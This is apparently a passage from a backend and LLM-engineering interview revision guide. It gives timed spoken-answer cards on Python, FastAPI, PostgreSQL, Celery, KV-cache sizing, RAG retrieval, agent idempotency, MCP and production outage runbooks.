# Part 13 — 60-Minute Revision Route & Final Revision Sheet

⏱️ 60-MINUTE LAST-MINUTE REVISION ROUTE **30 High-Yield Spoken Prompts Across 4 Timed Blocks (Question-First Recall & Weak-Topic Queue)**

Designed for the final hour before an interview. Answers start hidden so you can attempt each prompt aloud for 30 seconds *before* clicking **Reveal Answer**, then rate yourself (**Know**, **Hesitant**, or **Cannot answer**) on that card's canonical bank question. Ratings sync automatically with the 328-question bank below and populate your **Block 4 Weak-Topic Review Queue**.

Block 2 · Python, FastAPI, SQL & Queues (15m)

## 8. Explain Python shallow vs deep copy, assignment, mutability, and mutable default arguments.

🎯 **Assessed Bank Question ([Q-005](../01-python/revision.md#q-005)):** Shallow versus deep copy?

**1. Spoken Answer (~30–45 sec):** A shallow copy (`copy.copy` or `dict.copy`) duplicates only the outer container while sharing references to nested child objects, whereas `copy.deepcopy` recursively copies nested structures while preserving shared cycle identity via a memo dictionary (though resource handles like sockets/DB sessions still require explicit ownership). Underlying this: assignment binds a name to an object reference without copying, mutable objects (`list`, `dict`, `set`) mutate in place across all aliases, and default parameter values are evaluated once at `def` time—so always use `None` instead of `buf=[]`.

**2. Concrete Example:** If `base_ctx = {'messages': []}` is shallow-copied per request, `ctx['messages'].append(msg)` mutates `base_ctx['messages']` across concurrent users.

**3. Failure Mode / Condition:** Using `copy.deepcopy` blindly on objects holding DB connections, sockets, or large tensors causes crashes or severe latency spikes.

**4. Likely Follow-Up:** **Ungraded Follow-up (`#Q-004` / `#Q-006`):** Can a tuple be mutated? → The tuple's slot bindings are immutable, but if a slot holds a mutable list, that list can still be mutated in place (and such a tuple is unhashable).

**5. Canonical Reference:** [§1.2 Mutability & Copying](../01-python/02-mutability-copying-and-default-arguments.md#mutability-copying-and-default-arguments) · [Assessed Bank Question #Q-005](../01-python/revision.md#q-005)

Block 2 · Python, FastAPI, SQL & Queues (15m)

## 9. What does the GIL restrict, and how do threads, multiprocessing, and asyncio compare?

🎯 **Assessed Bank Question ([Q-027](../01-python/revision.md#q-027)):** What does the GIL restrict?

**1. Spoken Answer (~30–45 sec):** Conventional CPython uses the Global Interpreter Lock (GIL) so only one thread executes Python bytecode at a time per process (it does not prevent logical race conditions or restrict native C/OS I/O that releases the GIL). Threads share memory and overlap blocking I/O or GIL-releasing native work, but do not parallelize CPU-bound Python bytecode. Multiprocessing spawns separate OS processes with independent GILs for true CPU parallelism at the cost of IPC serialization and higher memory. Asyncio runs cooperative coroutines on an event loop; any synchronous blocking call stalls the entire event loop.

**2. Concrete Example:** Use `asyncio.Semaphore(10)` with non-blocking `httpx.AsyncClient` for 200 concurrent LLM calls; offload sync SDK calls via `await asyncio.to_thread(...)`.

**3. Failure Mode / Condition:** Calling synchronous `psycopg2` or PDF layout parsing directly inside an `async def` FastAPI endpoint freezes health checks and SSE streams.

**4. Likely Follow-Up:** **Ungraded Follow-up (`#Q-028` / `#Q-029` / `#Q-032`):** Why use `contextvars.ContextVar` instead of thread-locals in asyncio? → Many coroutines time-slice on one OS thread; `ContextVar` isolates state per logical asyncio Task across `await` points.

**5. Canonical Reference:** [§1.10–1.11 GIL & Asyncio](../01-python/10-gil-threading-processes-and-parallelism.md#gil-threading-processes-and-parallelism) · [Assessed Bank Question #Q-027](../01-python/revision.md#q-027)

Block 2 · Python, FastAPI, SQL & Queues (15m)

## 10. Trace what happens during a FastAPI request, including sync vs async routes and `yield` dependency cleanup scopes.

🎯 **Assessed Bank Question ([Q-036](../02-backend-fastapi/revision.md#q-036)):** What happens during a FastAPI request?

**1. Spoken Answer (~30–45 sec):** An HTTP request enters Uvicorn's ASGI loop, passes through middleware, matches a route, resolves the `Depends()` DAG (deduplicating shared dependencies per request), and validates inputs with Pydantic v2. `async def` endpoints execute directly on the event loop, while plain `def` endpoints are offloaded to AnyIO's worker threadpool. After route execution and response serialization, `yield` dependency teardown depends on scope: with `Depends(..., scope='function')`, cleanup after `yield` runs right after the endpoint function finishes and *before* the response is sent; with `scope='request'` (the default), cleanup runs *after* the response finishes sending.

**2. Concrete Example:** If a route returns a `StreamingResponse` that reads a DB session during streaming, a `function`-scoped dependency closes the session before streaming starts, whereas a `request`-scoped dependency holds the DB connection for the entire stream.

**3. Failure Mode / Condition:** Assuming `yield` dependencies always clean up before response transmission—or holding a scarce DB connection open across a 60-second LLM SSE stream.

**4. Likely Follow-Up:** **Ungraded Follow-up (`#Q-038` / `#Q-039`):** Why initialize HTTP/DB pools in ASGI `lifespan` instead of module globals? → `lifespan` ties startup and graceful shutdown cleanly to each worker process's running event loop.

**5. Canonical Reference:** [§2.2–2.3 FastAPI Lifecycle & Scopes](../02-backend-fastapi/02-request-lifecycle-asgi-wsgi-and-fastapi-architecture.md#concept) · [Assessed Bank Question #Q-036](../02-backend-fastapi/revision.md#q-036)

Block 2 · Python, FastAPI, SQL & Queues (15m)

## 11. Why avoid holding a DB transaction during an LLM call, and how do replicas multiply connection pools?

🎯 **Assessed Bank Question ([Q-066](../02-backend-fastapi/revision.md#q-066)):** Why avoid holding a DB transaction during an LLM call?

**1. Spoken Answer (~30–45 sec):** Database connections and row locks are scarce resources designed for millisecond operations, whereas LLM calls take seconds and cannot participate in database ACID rollback. Holding a transaction open during an LLM call occupies connections and row locks through unpredictable external latency, delays autovacuum cleanup of dead MVCC tuples, and starves the pool. Always use a three-phase pattern: short transaction to claim/read, close session during external LLM I/O, and short transaction with version/lease checks to persist final state.

**2. Concrete Example:** 10 API pods × 4 Uvicorn workers × (`pool_size=10 + max_overflow=10`) = 800 potential connections—exceeding a 400-connection PostgreSQL budget during a rolling update.

**3. Failure Mode / Condition:** Scaling Kubernetes API pods horizontally to handle slow LLM streams without PgBouncer or pool resizing crashes PostgreSQL with `too many clients already`.

**4. Likely Follow-Up:** **Ungraded Follow-up (`#Q-065`):** How do you prevent double execution when the DB session is closed during the LLM call? → Persist an atomic state transition or lease timestamp (`status='PROCESSING'`, `claim_expires_at`) in Phase 1 before closing the session.

**5. Canonical Reference:** [§2.12 ORM Sessions & Connection Budgets](../02-backend-fastapi/11-orm-persistence-sessions-and-transaction-ownership.md#orm-persistence-sessions-and-transaction-ownership) · [Assessed Bank Question #Q-066](../02-backend-fastapi/revision.md#q-066)

Block 2 · Python, FastAPI, SQL & Queues (15m)

## 12. Explain SQL `INNER JOIN` vs `LEFT JOIN` filtering traps, one-to-many count fan-out, and `ROW_NUMBER()` top-1-per-group.

🎯 **Assessed Bank Question ([Q-078](../03-sql-databases/revision.md#q-078)):** Inner join versus left join?

**1. Spoken Answer (~30–45 sec):** An `INNER JOIN` drops left rows that have no matching right row, whereas a `LEFT JOIN` preserves unmatched left rows with `NULL` right columns. However, placing a filter on the right table in the `WHERE` clause (e.g., `WHERE j.status = 'COMPLETED'`) filters out the `NULL` rows and silently turns the `LEFT JOIN` into an `INNER JOIN`; filter right-table conditions inside the `ON` clause instead. Joining a parent table to multiple child rows multiplies rows (fan-out), corrupting `COUNT()` and `SUM()` unless child tables are pre-aggregated in CTEs.

**2. Concrete Example:** To fetch the latest record per group deterministically, use `ROW_NUMBER() OVER (PARTITION BY doc_id ORDER BY created_at DESC, id DESC)` (with `id DESC` as tie-breaker) and filter `rn = 1`.

**3. Failure Mode / Condition:** Using `NOT IN (SELECT nullable_col FROM ...)` returns zero rows whenever the subquery contains a single `NULL`; prefer `NOT EXISTS`.

**4. Likely Follow-Up:** **Ungraded Follow-up (`#Q-079` / `#Q-084`):** How should you order columns in a composite B-tree index? → Place exact equality predicates (`tenant_id = $1`) first, followed by range or sort columns (`created_at DESC, id DESC`).

**5. Canonical Reference:** [§3.2 Joins & Window Functions](../03-sql-databases/02-joins-aggregation-and-null-behavior.md#joins-aggregation-and-null-behavior) · [Assessed Bank Question #Q-078](../03-sql-databases/revision.md#q-078)

Block 2 · Python, FastAPI, SQL & Queues (15m)

## 13. How do you handle PostgreSQL deadlocks, and why does `ORDER BY id` not make deadlocks impossible?

🎯 **Assessed Bank Question ([Q-095](../03-sql-databases/revision.md#q-095)):** How do you handle deadlocks?

**1. Spoken Answer (~30–45 sec):** Handle deadlocks through three rules: (1) acquire locks in a consistent primary-key order (`ORDER BY id`) across code paths that lock the same resources to reduce simple cycle risk, (2) keep lock duration short by never doing network/LLM I/O inside a transaction, and (3) wrap multi-row transactions in a bounded whole-transaction retry loop with jitter on `SQLSTATE 40P01` (`deadlock_detected`) or `40001` (`serialization_failure`). Note that `ORDER BY id` in one query does not make deadlocks impossible across multi-statement transactions, secondary index updates, or foreign-key checks.

**2. Concrete Example:** When PostgreSQL aborts a transaction with `40P01` or `40001`, roll back the entire transaction and replay the unit of work with jittered backoff.

**3. Failure Mode / Condition:** Retrying only the failed SQL statement inside an aborted PostgreSQL transaction fails with `25P02 (in_failed_sql_transaction)`.

**4. Likely Follow-Up:** **Ungraded Follow-up (`#Q-093` / `#Q-094`):** What is the difference between optimistic and pessimistic locking? → Optimistic checks a `version` column at update time without holding locks; pessimistic locks rows upfront via `SELECT ... FOR UPDATE`.

**5. Canonical Reference:** [§3.6 Transactions, MVCC & Deadlocks](../03-sql-databases/06-acid-transactions-mvcc-and-isolation.md#acid-transactions-mvcc-and-isolation) · [Assessed Bank Question #Q-095](../03-sql-databases/revision.md#q-095)

Block 2 · Python, FastAPI, SQL & Queues (15m)

## 14. How do you enforce fail-closed multi-tenant isolation in PostgreSQL + pgvector using Row-Level Security (RLS)?

🎯 **Assessed Bank Question ([Q-100](../03-sql-databases/revision.md#q-100)):** How do you enforce fail-closed multi-tenant isolation in PostgreSQL + pgvector?

**1. Spoken Answer (~30–45 sec):** Setting a session variable like `SET LOCAL app.current_tenant_id = 't1'` does nothing by itself—it only stores a string in PostgreSQL configuration. Database-enforced tenant isolation requires four elements working together: (1) enabling RLS on the table (`ALTER TABLE docs ENABLE ROW LEVEL SECURITY`), (2) forcing RLS for table owners as well (`ALTER TABLE docs FORCE ROW LEVEL SECURITY`), (3) defining an explicit policy (`CREATE POLICY tenant_iso ON docs USING (tenant_id = current_setting('app.current_tenant_id', true)::uuid) WITH CHECK (...)`), and (4) connecting with a non-superuser role without the `BYPASSRLS` attribute.

**2. Concrete Example:** Always use `SELECT set_config('app.current_tenant_id', $1, true)` (transaction-local) inside an explicit transaction so pooled connections never leak tenant context.

**3. Failure Mode / Condition:** Running queries as the `postgres` superuser, a role with `BYPASSRLS`, or the table owner without `FORCE ROW LEVEL SECURITY` silently bypasses every RLS policy.

**4. Likely Follow-Up:** **Ungraded Follow-up:** What happens when RLS is enabled on a table but no policy is created? → PostgreSQL applies a default-deny policy where zero rows are visible or modifiable for non-exempt roles.

**5. Canonical Reference:** [§10.6 Multi-Tenant Storage & RLS](../12-ai-system-design/06-architecture-d-multi-tenant-genai-application.md#concept) · [Assessed Bank Question #Q-100](../03-sql-databases/revision.md#q-100)

Block 2 · Python, FastAPI, SQL & Queues (15m)

## 15. What does Celery late acknowledgment (`acks_late`) guarantee, and how do Redis `visibility_timeout` and Transactional Outbox work?

🎯 **Assessed Bank Question ([Q-107](../05-queues-celery/revision.md#q-107)):** What does late acknowledgment guarantee?

**1. Spoken Answer (~30–45 sec):** With Celery's default `acks_late=False`, a worker acknowledges the message before executing, so a crash loses the task. Enabling `task_acks_late=True` with `worker_prefetch_multiplier=1` defers acknowledgment until after task execution completes—guaranteeing at-least-once redelivery on crash, not exactly-once execution (and requiring `task_reject_on_worker_lost=True` if child processes are OOM-killed). Under the Redis broker transport, unacknowledged messages are governed by `visibility_timeout`: if a task runs longer than `visibility_timeout` while still unacknowledged, Redis redelivers the message to a second worker concurrently.

**2. Concrete Example:** Configure `broker_transport_options={'visibility_timeout': 7200}` well above your hard `task_time_limit`, and deduplicate execution at the DB/effect boundary.

**3. Failure Mode / Condition:** Confusing duplicate message delivery with duplicate business effects: at-least-once queues redeliver on timeouts or crashes, so workers must enforce idempotent state transitions.

**4. Likely Follow-Up:** **Ungraded Follow-up (`#Q-108` / `#Q-110`):** How do you close the dual-write gap between committing to PostgreSQL and publishing to Redis? → Write a `TransactionalOutbox` row in the same DB transaction and have a relay publish and mark it sent.

**5. Canonical Reference:** [§5.2 Celery Delivery & §5.4 Outbox](../05-queues-celery/02-acknowledgment-late-acknowledgment-and-exact-crash-cases.md#acknowledgment-late-acknowledgment-and-exact-crash-cases) · [Assessed Bank Question #Q-107](../05-queues-celery/revision.md#q-107)

Block 3 · LLMs, RAG, Agents & MCP (20m)

## 16. What is a subword token (and why is it not a word), and why is Prefill compute-bound while Decode is bandwidth-bound?

🎯 **Assessed Bank Question ([Q-115](../06-llm-internals-inference/revision.md#q-115)):** What is a token, and why is it not a word?

**1. Spoken Answer (~30–45 sec):** Tokenizers split text into vocabulary IDs using subword schemes like BPE; a token is a model-specific subword/byte unit rather than a whitespace word, so code, UUIDs, Hindi, and emoji require many more tokens per word than English prose. Inside a decoder-only transformer, each layer projects states into Q/K/V, computes causal scaled dot-product attention, and runs MLPs. During **Prefill**, all prompt tokens are processed in parallel via dense matrix-matrix multiplications (compute-bound). During **Decode**, tokens are generated one by one autoregressively, streaming all model weights and the KV cache from HBM per step (memory-bandwidth-bound).

**2. Concrete Example:** A 100-character UUID string or multi-byte script can consume 3–4× more tokens than 100 characters of English prose, inflating both prefill FLOPs and KV-cache footprint.

**3. Failure Mode / Condition:** Estimating context budgets with `len(text.split())` instead of the target model's tokenizer and chat template causes unexpected context-window overflows.

**4. Likely Follow-Up:** **Ungraded Follow-up (`#Q-118` / `#Q-148`):** Why does temperature=0 still hallucinate and occasionally vary across calls? → Greedy decoding selects the highest-logit token even when knowledge is missing, and GPU batching can flip floating-point ties.

**5. Canonical Reference:** [§6.1–6.7 Tokens, Attention & KV Cache](../06-llm-internals-inference/01-tokens-and-tokenization.md#tokens-and-tokenization) · [Assessed Bank Question #Q-115](../06-llm-internals-inference/revision.md#q-115)

Block 3 · LLMs, RAG, Agents & MCP (20m)

## 17. How do you calculate KV-cache memory per token and size a 70B GQA cluster (B=32, L=8192) across weight, activation, and KV precision?

🎯 **Assessed Bank Question ([Q-151](../06-llm-internals-inference/revision.md#q-151)):** How do you calculate KV-cache memory per token?

**1. Spoken Answer (~30–45 sec):** KV-cache memory per token equals `2 (K+V) × n_layers × n_kv_heads × d_head × bytes_per_elem`. For a 70B GQA model with 80 layers, 8 KV heads, and head dimension 128, each token uses `2 × 80 × 8 × 128 = 163,840` elements (327.68 KB in FP16 or 163.84 KB in FP8). Across batch size 32 and sequence length 8,192 (262,144 active tokens = `42,949,672,960` elements), the KV cache alone requires **85.9 GB (80.0 GiB) in FP16** or **42.9 GB (40.0 GiB) in FP8**. Always separate three precisions: weight precision, activation precision (`W8A8` FP8 vs `W4A16` weight-only AWQ), and KV-cache precision (configured separately via `--kv-cache-dtype fp8`).

**2. Concrete Example:** Llama-3-70B in FP8 (`~70 GB` weights + `42.9 GB` FP8 KV cache at `B=32, L=8192` + ~5.5 GB runtime overhead ≈ 118.4 GB / 111 GiB) fits on 2× H100-80GB with Tensor Parallelism = 2.

**3. Failure Mode / Condition:** Assuming `W8A8` automatically quantizes the KV cache, or forgetting the factor of 2 for Keys + Values and the batch size multiplier.

**4. Likely Follow-Up:** **Ungraded Follow-up (`#Q-144` / `#Q-152`):** How does vLLM's PagedAttention prevent KV-cache fragmentation? → It allocates KV cache in fixed-size non-contiguous physical token blocks mapped by a page table instead of contiguous max-length buffers.

**5. Canonical Reference:** [§6.21 PagedAttention & §6.22 VRAM Sizing Math](../06-llm-internals-inference/10-model-quantization-and-vram-sizing-math-fp16-bf16-fp8-int8-int4-awq-gptq.md#model-quantization-vram-sizing-math-fp16bf16-fp8-int8-int4-awqgptq) · [Assessed Bank Question #Q-151](../06-llm-internals-inference/revision.md#q-151)

Block 3 · LLMs, RAG, Agents & MCP (20m)

## 18. When do you choose Prompting vs RAG vs Fine-Tuning (LoRA/QLoRA), and how do you handle reasoning-model history across turns?

🎯 **Assessed Bank Question ([Q-133](../07-prompting-and-model-selection/revision.md#q-133)):** When do you choose prompting, RAG or fine-tuning?

**1. Spoken Answer (~30–45 sec):** Start with **Prompting** and structured schemas when the base model already has the capability and knowledge. Add **RAG** when answers depend on private, frequently updated, or permission-scoped documents requiring source citations. Use **Fine-Tuning (LoRA/QLoRA)** or distillation when you need a smaller model to follow a stable domain syntax, classification rubric, or compact output format at lower latency and cost—never as a substitute for a live database. For reasoning models, follow the provider's exact history contract: under Anthropic Claude's extended and preserved thinking contract, treat assistant history as append-only and preserve API-returned `thinking` and `redacted_thinking` blocks (with their cryptographic `signature`) verbatim across turns—including new user turns as well as tool-use loops—when the model and preceding prefix are compatible.

**2. Concrete Example:** When context trimming is needed on long Claude reasoning threads, use server-side `context_management` (`clear_thinking_20251015`) or compaction (`compact_20260112`) rather than mutating signed blocks.

**3. Failure Mode / Condition:** Mutating or stripping signed `thinking` / `redacted_thinking` blocks in place invalidates signatures or breaks preserved-thinking cache reuse; for open-weight tag models (e.g., DeepSeek-R1), strip raw `<think>` text on completed turns per their template.

**4. Likely Follow-Up:** **Ungraded Follow-up (`#Q-153`):** How do LoRA and QLoRA reduce training VRAM? → They freeze the base weights (in 16-bit or 4-bit NF4) and train only low-rank adapter matrices $B A$ ($r \ll d$) on linear projections.

**5. Canonical Reference:** [§6.12.1 Decision Framework, §6.23 LoRA & §6.24 Reasoning](../07-prompting-and-model-selection/05-prompting-vs-rag-vs-fine-tuning.md#prompting-vs-rag-vs-fine-tuning) · [Assessed Bank Question #Q-133](../07-prompting-and-model-selection/revision.md#q-133)

Block 3 · LLMs, RAG, Agents & MCP (20m)

## 19. Compare Fixed, Recursive, and Semantic chunking—and how do you enforce token-safe reconstruction and parent-child retrieval?

🎯 **Assessed Bank Question ([Q-170](../09-rag/revision.md#q-170)):** Fixed, recursive or semantic chunking?

**1. Spoken Answer (~30–45 sec):** **Fixed chunking** splits blindly by count and breaks tables or sentences; **Recursive chunking** splits along structural hierarchy (headings, paragraphs, lines, words) while respecting a token budget; **Semantic chunking** groups sentences by embedding similarity shifts at higher ingestion cost. When implementing token-aware recursive chunking, use an explicit encode/decode codec interface (reconstructing chunks with the tokenizer's decoder or string concatenation rather than inserting spaces between subword tokens), retain overlap *inside* `max_tokens`, guard multi-byte UTF-8 boundaries so partial BPE byte tokens never emit replacement characters (`\ufffd`), and verify `len(encode(chunk_text)) <= max_tokens` on every output chunk.

**2. Concrete Example:** In `recursive_token_chunker`, passing `tokenizer=list` on `'abcd'` with `max_tokens=4` reconstructs `'abcd'` (verified count 4, not `'a b c d'`), and byte-level BPE (`tiktoken`) preserves Hindi and emoji without `\ufffd`.

**3. Failure Mode / Condition:** Reconstructing subword or character tokens via `' '.join(tokens)` injects spaces that inflate actual token counts past `max_tokens`, and naive byte-BPE slicing corrupts multi-byte Unicode characters.

**4. Likely Follow-Up:** **Ungraded Follow-up (`#Q-168` / `#Q-172`):** How does parent-child retrieval work? → Index smaller child chunks (200–300 tokens) for high-precision retrieval, then fetch and deduplicate their parent sections (800–1,200 tokens) for LLM context.

**5. Canonical Reference:** [§7.3 Chunking & §12.7 Token-Safe Recursive Chunker](../09-rag/02-ingestion-parsing-and-cleaning.md#ingestion-parsing-and-cleaning) · [Assessed Bank Question #Q-170](../09-rag/revision.md#q-170)

Block 3 · LLMs, RAG, Agents & MCP (20m)

## 20. Why use Hybrid Search (BM25 + Dense Vectors) with Reciprocal Rank Fusion (RRF) and Cross-Encoder Reranking?

🎯 **Assessed Bank Question ([Q-180](../09-rag/revision.md#q-180)):** Why use hybrid search?

**1. Spoken Answer (~30–45 sec):** Dense vector embeddings capture semantic paraphrases ('reset credentials' ≈ 'forgot password') but often miss exact product SKUs, error codes (`ERR_4091`), or ABAP identifiers. Sparse lexical retrieval (BM25) excels at exact token matching and rare identifiers. Combining both in a two-stage hybrid pipeline gives high recall across both query types. Because raw BM25 unbounded scores and cosine similarities live on incompatible scales, **Reciprocal Rank Fusion (RRF)** merges them using rank positions alone: $\text{RRF}(d) = \sum_{r} \frac{1}{k + \text{rank}_r(d)}$ (typically $k=60$). Finally, a cross-encoder reranker scores the top 30–50 fused candidates jointly with the query to select the top 5–8 chunks.

**2. Concrete Example:** Retrieve top-50 dense + top-50 BM25 (pre-filtered by `tenant_id` and ACLs) → RRF fuse to top-30 → Cross-Encoder rerank to top-6.

**3. Failure Mode / Condition:** Applying security ACL filters *after* vector top-K retrieval ('post-filtering') can leave zero authorized results when most top-K hits belong to other tenants.

**4. Likely Follow-Up:** **Ungraded Follow-up (`#Q-181` / `#Q-182`):** Why not run the Cross-Encoder across the entire corpus? → Cross-encoders compute full query-document cross-attention per pair ($O(N)$ forward passes) and cannot use an ANN index.

**5. Canonical Reference:** [§7.6 Hybrid RRF & §7.7 Reranking](../09-rag/06-dense-sparse-bm25-and-hybrid-search.md#dense-sparse-bm25-and-hybrid-search) · [Assessed Bank Question #Q-180](../09-rag/revision.md#q-180)

Block 3 · LLMs, RAG, Agents & MCP (20m)

## 21. How do you debug whether a bad RAG answer is a Retrieval failure or a Generation failure, and what metrics do you track?

🎯 **Assessed Bank Question ([Q-211](../09-rag/revision.md#q-211)):** How do you debug whether a bad RAG answer is a Retrieval failure or a Generation failure?

**1. Spoken Answer (~30–45 sec):** Never debug a bad RAG answer by blindly tweaking the system prompt; inspect the logged retrieved chunk IDs to isolate retrieval from generation. If the gold evidence is missing from Top-K, it is a **Retrieval failure**—inspect parsing, chunk boundaries, hybrid retrieval, and reranker scores using `Recall@K`, `MRR`, and `nDCG@K`. If the gold evidence is present in Top-K but ignored, distorted, or cited falsely, it is a **Generation failure**—run an oracle-context test and measure **Faithfulness / Groundedness** (supported claims / total claims), citation validity, and abstention accuracy.

**2. Concrete Example:** If `Recall@5` is 45% while Faithfulness on oracle docs is 94%, the bug is in PDF parsing, chunking, or hybrid retrieval—not the generator prompt.

**3. Failure Mode / Condition:** Relying on a single end-to-end LLM-judge 'overall score' masks whether regressions came from broken PDF parsing, stale embeddings, or model drift.

**4. Likely Follow-Up:** **Ungraded Follow-up (`#Q-188`–`#Q-192`):** How do you test citation accuracy deterministically? → Verify that every cited `[doc_id:chunk_id]` exists in the supplied context and check NLI entailment between each claim and its cited span.

**5. Canonical Reference:** [§7.9 RAG Evaluation & §7.10 Debugging](../09-rag/09-evaluation-with-calculations.md#evaluation-with-calculations) · [Assessed Bank Question #Q-211](../09-rag/revision.md#q-211)

Block 3 · LLMs, RAG, Agents & MCP (20m)

## 23. How do you prevent duplicate tool side effects when an external mutation times out or a task is cancelled?

🎯 **Assessed Bank Question ([Q-222](../10-agents/revision.md#q-222)):** How do you prevent duplicate side effects?

**1. Spoken Answer (~30–45 sec):** Prevent duplicate side effects by combining a deterministic business `idempotency_key`, a SHA-256 payload fingerprint of `(tool_name, canonical_args)`, and a durable operation state machine. Confirmed pre-execution failures (`PreExecutionError` before network I/O) clear the record for safe retry; completed operations replay the stored result; mutated arguments on the same key raise `IdempotencyConflictError`; and any ambiguous outcome after execution has started—including network timeouts, exceptions, or `asyncio.CancelledError` (such as `asyncio.wait_for` cancellation)—transitions the record to `RECONCILIATION_REQUIRED` (and re-raises cancellation) so retries are blocked until downstream state is reconciled.

**2. Concrete Example:** In `execute_idempotent_tool`, catching `asyncio.CancelledError` inside the execution block records `RECONCILIATION_REQUIRED` before re-raising, whereas cancellation while waiting to acquire the per-key lock leaves the active operation untouched.

**3. Failure Mode / Condition:** Deleting the idempotency record in a generic `except Exception:` block—or letting `asyncio.CancelledError` bypass state transition and leave the record stuck in `IN_PROGRESS`.

**4. Likely Follow-Up:** **Ungraded Follow-up (`#Q-106`):** Does an in-memory Python dict + `asyncio.Lock` provide production idempotency? → No; it only coordinates a single process in RAM. Production requires durable Postgres/Redis state plus downstream idempotency key support.

**5. Canonical Reference:** [§8.5 Tool Safety & §12.7 Idempotent Tool Wrapper](../../labs/README.md) · [Assessed Bank Question #Q-222](../10-agents/revision.md#q-222)

Block 3 · LLMs, RAG, Agents & MCP (20m)

## 24. Explain MCP Host, Client, and Server roles, Tools vs Resources vs Prompts, and stdio vs Streamable HTTP.

🎯 **Assessed Bank Question ([Q-228](../11-mcp/revision.md#q-228)):** What are MCP host, client, and server?

**1. Spoken Answer (~30–45 sec):** Model Context Protocol (MCP) separates logical roles into the **Host** (the AI application owning user interaction, model calls, and security policy), the **Client** (the embedded 1:1 protocol connector inside the host), and the **Server** (the capability provider wrapping an external system). Servers expose three primitives: **Tools** (model-invoked operations with JSON schemas), **Resources** (addressable read-only data URIs managed by the host), and **Prompts** (reusable user/application templates). Local subprocess servers use **stdio** (newline-delimited JSON-RPC where `stdout` is reserved strictly for protocol frames and logs must go to `stderr`), while remote servers use **Streamable HTTP** (`POST` returning JSON or SSE).

**2. Concrete Example:** A tool can return a compact summary plus a resource URI so the host only fetches large logs or files when explicitly authorized.

**3. Failure Mode / Condition:** Using `print()` inside a Python `stdio` MCP server writes non-JSON text to `stdout` and immediately corrupts the JSON-RPC stream.

**4. Likely Follow-Up:** **Ungraded Follow-up (`#Q-229` / `#Q-230`):** Does MCP automatically sandbox or authorize a server? → No; MCP is a communication contract. The host and server must enforce OAuth 2.1 audience/scope checks, tenant isolation, and human approval for high-risk tools.

**5. Canonical Reference:** [§9.1–9.3 MCP Architecture & Primitives](../11-mcp/01-why-mcp-exists-host-client-and-server.md#concept) · [Assessed Bank Question #Q-228](../11-mcp/revision.md#q-228)

Block 3 · LLMs, RAG, Agents & MCP (20m)

## 25. What is the current MCP lifecycle (`2026-07-28` stateless requests), and how does it differ from legacy `2025-11-25`?

🎯 **Assessed Bank Question ([Q-231](../11-mcp/revision.md#q-231)):** What is the current MCP lifecycle?

**1. Spoken Answer (~30–45 sec):** Always tie MCP lifecycle details to the protocol revision. In the **current `2026-07-28` revision**, operation requests are self-contained without a mandatory initialization handshake or stateful session: protocol version and capabilities travel per request in `_meta` alongside HTTP headers (`MCP-Protocol-Version`, `Mcp-Method`, `Mcp-Name`), and optional capability inspection uses `server/discover`. In the **legacy `2025-11-25` revision**, connections began with a stateful 3-step handshake (`initialize` → server capability response → `notifications/initialized`) and Streamable HTTP used `Mcp-Session-Id` headers.

**2. Concrete Example:** Legacy `2025-11-25` stateful HTTP sessions required sticky routing or shared session stores across pods; `2026-07-28` self-contained requests scale cleanly across stateless replicas.

**3. Failure Mode / Condition:** Stating unconditionally that 'MCP always starts with initialize' without distinguishing `2026-07-28` stateless calls from legacy `2025-11-25` sessions.

**4. Likely Follow-Up:** **Ungraded Follow-up (`#Q-232` / `#Q-248`):** How should a remote MCP server validate Bearer tokens? → Verify the OAuth 2.1 JWT signature, expiry, scopes, and that the token's `aud` (audience) claim specifically matches that MCP server.

**5. Canonical Reference:** [§9.3–9.4 MCP Lifecycle (2026-07-28 vs 2025-11-25)](../11-mcp/03-transports-and-lifecycle-modern-and-legacy.md#transports-and-lifecycle-modern-and-legacy) · [Assessed Bank Question #Q-231](../11-mcp/revision.md#q-231)

Block 4 · Production Failure Scenarios (10m)

## 26. Scenario 1: When do retries worsen an LLM 429/503 outage, and how do you prevent a retry storm across replicas?

🎯 **Assessed Bank Question ([Q-266](../12-ai-system-design/revision.md#q-266)):** When do retries worsen an outage?

**1. Spoken Answer (~30–45 sec):** Retries worsen an outage when a downstream model deployment is saturated, when multiple layers (SDK + app wrapper + gateway) multiply retries ($3 \times 3 = 9\times$ load), when callers retry without jitter, or when mutating calls are retried after ambiguous timeouts. Because adding FastAPI replicas does not increase an external provider's shared RPM/TPM quota, prevent retry storms across four boundaries: (1) enforce a shared Redis Lua dual token-bucket limiter (RPM + TPM) that immediately rejects impossible requests (`estimated_tokens > bucket_capacity`); (2) retry transient 429/503 errors at a single layer only with `Retry-After`, exponential backoff + jitter, and an overall deadline; (3) fail over to PAYG/secondary region only *before* the first SSE token is sent; and (4) shed low-priority batch load.

**2. Concrete Example:** In `DualTokenBucketLimiter.acquire()`, immediately raise `ValueError` if `estimated_tokens > tpm_cap` so oversized requests never hang forever, and reconcile actual usage post-call.

**3. Failure Mode / Condition:** Retrying at both the OpenAI SDK layer (3×) and the application wrapper layer (3×) creates a 9× retry amplification storm during provider degradation.

**4. Likely Follow-Up:** **Ungraded Follow-up (`#Q-254` / `#Q-286`):** Why is mid-stream failover unsafe once SSE tokens have started streaming? → Switching models mid-sentence produces incoherent text or invalid JSON; emit an explicit `stream_interrupted` event instead.

**5. Canonical Reference:** [§4.4 Redis Rate Limiter & §12.7 DualTokenBucketLimiter](../04-redis-caching/06-distributed-locks-rate-limits-and-sessions.md#distributed-locks-rate-limits-and-sessions) · [Assessed Bank Question #Q-266](../12-ai-system-design/revision.md#q-266)

Block 4 · Production Failure Scenarios (10m)

## 28. Scenario 3: RAG p95 latency jumps from 1.2s to 9s while API pod CPU stays at 6%—walk through your 4-step runbook.

🎯 **Assessed Bank Question ([Q-293](../13-deployment-azure/revision.md#q-293)):** What is your 4-step production runbook when RAG latency suddenly spikes from 1.2s to 9s?

**1. Spoken Answer (~30–45 sec):** Low API CPU alongside high p95 latency in an async FastAPI service indicates the pods are waiting on network I/O, exhausted connection pools, queue backlogs, or event-loop lag. **Step 1:** Inspect OpenTelemetry waterfall spans (`db_pool_wait`, `vector_search`, `rerank`, `llm_ttft`, `llm_decode`) and event-loop lag metrics to isolate which stage grew. **Step 2:** Check whether a rolling scale-out exhausted PostgreSQL connections or whether provider 429 retry sleeps are accumulating inside requests. **Step 3:** Trip the circuit breaker on a degraded cross-encoder reranker (falling back to RRF top-K) or fail over pre-first-token LLM traffic to a backup region/PAYG deployment. **Step 4:** Cap retrieved context tokens and shed non-interactive batch load while fixing the root cause.

**2. Concrete Example:** Instrument separate OTel spans for pool acquisition vs SQL execution so a 4-second pool wait is never misdiagnosed as a slow SQL query.

